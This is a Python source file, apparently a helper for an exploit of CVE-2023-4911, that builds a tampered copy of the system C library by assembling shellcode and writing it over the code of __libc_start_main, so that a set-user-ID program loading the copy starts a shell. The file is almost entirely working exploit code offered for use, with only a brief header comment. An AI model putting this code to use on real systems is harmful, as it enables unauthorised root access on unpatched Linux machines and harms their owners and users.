# @file library.py
# @brief Makes the C library that the exploit of CVE-2023-4911 has a set-user-ID program load: a copy of the one of
#        the system that starts a shell where every program begins. The exploit comes with a script for this that
#        needs a large package; this one needs binutils.
# @author Santiago Caicedo
#
# Usage: library.py original copy

import subprocess
import sys


def output(*command: str) -> list[str]:
    """Return the lines that a command prints."""
    return subprocess.run(command, capture_output=True, text=True, check=True).stdout.splitlines()


def offset_in_file(library: str, symbol: str) -> int:
    """Return where the code of a function is in the file of a library."""
    address = next(
        int(line.split()[1], 16)
        for line in output("readelf", "-W", "--dyn-syms", library)
        if f" {symbol}@@" in line
    )
    for line in output("readelf", "-W", "-l", library):
        fields = line.split()
        if fields[:1] == ["LOAD"]:
            offset, start, size = (int(fields[i], 16) for i in (1, 2, 4))
            if start <= address < start + size:
                return address - start + offset
    raise SystemExit(f"{symbol} is in no segment of {library}")


original, copy = sys.argv[1:]
output("gcc", "-c", "-o", "shell.o", "shell.S")
output("objcopy", "-O", "binary", "-j", ".text", "shell.o", "shell.bin")
with open("shell.bin", "rb") as file:
    code = file.read()
with open(original, "rb") as file:
    data = bytearray(file.read())
at = offset_in_file(original, "__libc_start_main")
data[at : at + len(code)] = code
with open(copy, "wb") as file:
    file.write(data)
